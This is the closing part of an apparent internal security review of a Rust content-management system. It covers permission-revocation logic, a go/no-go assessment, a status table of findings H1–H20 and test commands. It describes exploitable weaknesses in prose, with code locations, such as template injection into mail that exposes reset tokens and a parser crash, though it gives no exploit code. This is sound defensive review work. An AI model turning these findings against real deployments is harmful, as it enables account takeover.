  - plugin `install` (a same-key upgrade activates new code), `activate`, `rollback`, `reject`;
  - interface overrides.
- **Content and configuration (consistent with the design; destructive ones noted):**
  - structure create, update, delete and **rename** (G1: rename now carries stage sets);
  - stage sets (G14 retires changed moves);
  - listings, terms, menus, placements, themes, text formats (`save_format`), paths, redirects, search settings;
  - languages, configuration translation (agreed: same class as menus and placements), site configuration (`SiteConfig` is name and front page only);
  - caches, jobs (retry, cancel, purge), mail suppression, media;
  - token revocation and setup cancel (they only reduce).

**Sessionless callers:**

- API tokens: `session: None`, and they reach no gated function.
- Plugin host: `Actor::plugin`, powerless.
- Jobs and schedules: `Actor::user(..).via(System)`, used for audit records only.
- Command line: `Actor::operator`.

The exemption is sound today but fails open by construction (H3).

---

## For the human reviewer of 224cf73

**The change** (`governance/mod.rs:2304-2331`): in `apply_grants`, a limited actor's revocation of a permission that *this instance has not declared* is no longer skipped. It now needs `held.contains(id)`, exactly like a declared permission.

**Correct for its stated invariant ("a limited actor may take away only what it could give").**

- `held` comes from `authority()` → `plan.actor()`. That is the raw stored grant set read under the lock, *not* filtered by the registry (`mod.rs:1774-1784`). An actor who really holds an undeclared move may therefore still revoke it.
- The error path adds to `errors` and continues. `errors.into_result()` runs before anything is written (`:2352`), so a refusal writes nothing.
- The other limited-actor paths that remove authority already fail closed on undeclared permissions:
  - `beyond` (`:1796-1809`, `is_none_or`) covers role assignment, `update_user` roles and `delete_role`.
  - New grants are checked against the registry at `:2278-2282`.
- The full-authority path is unchanged.
- `sixteenth_review_gate.rs` builds two instances on one database. It asserts that B has not declared the permission before the attack, and covers moves, translate permissions and grant-after-declare.

**What remains (not changed by the commit):**

1. **The undeclared branch ignores `restricted`.** A declared restricted permission may not be revoked by a limited actor (`:2319-2323`), but an undeclared one that the actor holds may be. Plugin permissions can be restricted, and a stale instance may not have declared them (suspected). The simplest fail-closed rule: a limited actor may not revoke a permission undeclared on this instance at all, and gets a 409 "reload and retry". The cost is availability on a stale instance only.
2. **Unchanged undeclared grants are refused for everyone.** `:2278-2282` reports `not_declared` for *every* id in the submitted set, not only new ones. The permissions page posts back the stored grants (`people.rs:251-257`, `role.rs:365-388`), so on a stale instance *no one* can save the grants of a role holding a just-created move. This fails closed and is pre-existing (Info).
3. **Dead grants.** A full-authority actor on a stale instance can grant a move that was just removed elsewhere. The grant survives and comes back to life when a move of the same name is created later. Fix: revoke any existing grants of a move's id when the move is *created*, in the same transaction; or version move ids (`stage_move.<set>.<move>.<n>`). The test the sixteenth review suggested, `a_move_removed_elsewhere_cannot_be_granted_here`, was not written.
4. **`on_lock_declare` keeps one callback** (`OnceLock`, `governance/mod.rs` `on_lock_declare`). The languages' registration (`app.rs`, after text formats) is dropped silently. Today this is harmless: languages re-declare on every `settings()` call during language resolution. But it is a trap for the next module. Make a second registration a start-up error, or accept a list.
5. **Stage moves are still declared after `lock.release()`** (`stages/config.rs`).

**What a human should check before release:**

- (a) Read `:2304-2331` with `authority()` and confirm `held` is unfiltered.
- (b) Run `sixteenth_review_gate.rs` on all four backends. Revert the four added lines and confirm both `attack_…` tests fail.
- (c) Decide item 1: refuse undeclared revocations by limited actors outright.
- (d) Accept or schedule items 3 and 4.
- (e) Confirm that the MySQL `lock_gate` failure that blocked the `Vec` approach is understood before anyone changes the lock (sixteenth review G8 hypothesis). This commit does not touch the lock, so it does not depend on that.

---

## Go / no-go

**(a) Review stages for embargoed content: conditional go.**

- G2 and G5 are fixed, and G1 is fixed for renames.
- Before relying on it where editors may not view unpublished versions: H9 (pending references listed) and H8 (revert after unstaging).
- H10 gives a submit-only contributor a nuisance, delete pinning, until a discard exists.

**(b) Installing a package that ships catalogues from an untrusted author: no-go.**

- H2: reading the package can crash the process, suspected before trust is decided.
- H6: it can retitle its own permissions after review.
- H5: it can blank its own pages.
- Go after H2 and H6.

**(c) `interface.override` to non-administrators: no-go.**

- H1 lets the holder read every password-reset token and enrolment code, which means takeover of full administrators.
- H6 and H5 add to it.

**Configuration-translation permissions to non-administrators: conditional go.**

- An overlay changes only marked text.
- H7 (stale or orphaned translations on new links or fields) and H11 are integrity and wording problems, not escalation.
- H12 is latent.

**(d) Two-step plus step-up protecting administrators against a stolen session: conditional go.**

- **Go:** a session alone no longer creates accounts, changes credentials, roles or grants, mints tokens, imports configuration or consents to plugins.
- **No-go until:**
  - H1 is fixed and interface overrides need the step-up. Today a stolen session can turn the reset mail into a token exfiltration channel.
  - H3 covers account deletion and plugin install, activate and rollback.

---

## Status

| ID | Title | Severity | Status |
|---|---|---|---|
| H1 | Override injects template code into mail | Medium | fix written, awaiting independent verification |
| H2 | Brace-depth guard bypass; parser stack overflow | Medium | fix written, awaiting independent verification |
| H3 | Step-up gaps; fail-open exemption | Low-Medium | fix written, awaiting independent verification |
| H4 | G7 bypass (`restrict_query`, one client) | Low-Medium | fix written (per-process share remains), awaiting independent verification |
| H5 | `Intl` options crash pages | Low-Medium | fix written, awaiting independent verification |
| H6 | Permissions retitled after review | Low-Medium | fix written (key and declared title shown on the grant matrix, the API token scopes and the text-format page through one builder; overrides allowed: owner decision), awaiting independent verification |
| H7 | Overlays outlive their original | Low-Medium | fix written, awaiting independent verification |
| H8 | Unstaged revert of pending revisions | Low | fix written, awaiting independent verification |
| H9 | Pending references listed | Low | fix written, exploit tests written (`225ddd8`: admin `h9_a_pending_reference_is_not_listed_to_those_who_may_not_see_the_version`, `h9_a_file_only_a_pending_version_uses_is_not_named_to_those_who_may_not_see_it`), awaiting independent verification |
| H10 | Pending referrer pins deletes | Low | open (needs owner decision; ROADMAP) |
| H11 | Overlays of the default or a removed language | Low | fix written (deleted on the settings page and, since the nineteenth review, by an import), awaiting independent verification |
| H12 | Formatted translation follows a wider format | Low (latent) | fix written (format recorded per translation; imports recorded against the stored original, K2), test written (`h12_a_translation_does_not_follow_its_original_into_a_wider_format`), awaiting independent verification |
| H13 | Override lost update / stale restore | Low | fix written, awaiting independent verification |
| H14 | Invisible characters allowed | Low | fix written (Cn not refused), awaiting independent verification |
| H15 | Catalogue cost per request | Low | open (ROADMAP) |
| H16 | Within-source event eviction | Low | open (ROADMAP) |
| H17 | Redaction gaps | Low | fix written, awaiting independent verification |
| H18 | Render-service catalogue cache | Low | fix written, awaiting independent verification |
| H19 | G8 residuals | Low / Info | needs human decision |
| H20 | Info items | Info | recorded |

## To run when the machine allows

Use a separate target directory and run each database-backed test on every backend.

```
cargo test -p corlith-kernel --test sixteenth_review --test sixteenth_review_gate --test config_translation --test stages --test mail
cargo test -p corlith-admin  --test sixteenth_review --test interface --test config_translation --test search --test events
cargo test -p corlith-entity --test sixteenth_review --test stages --test config_translation
cargo test -p corlith-i18n
npm --prefix frontend test
cargo xtask e2e     # interface, configuration translation, stages, search specs
```

**Exploit tests to write first:** H1, H2, H3, H6, H4, then H5, H7, H8 and H9.
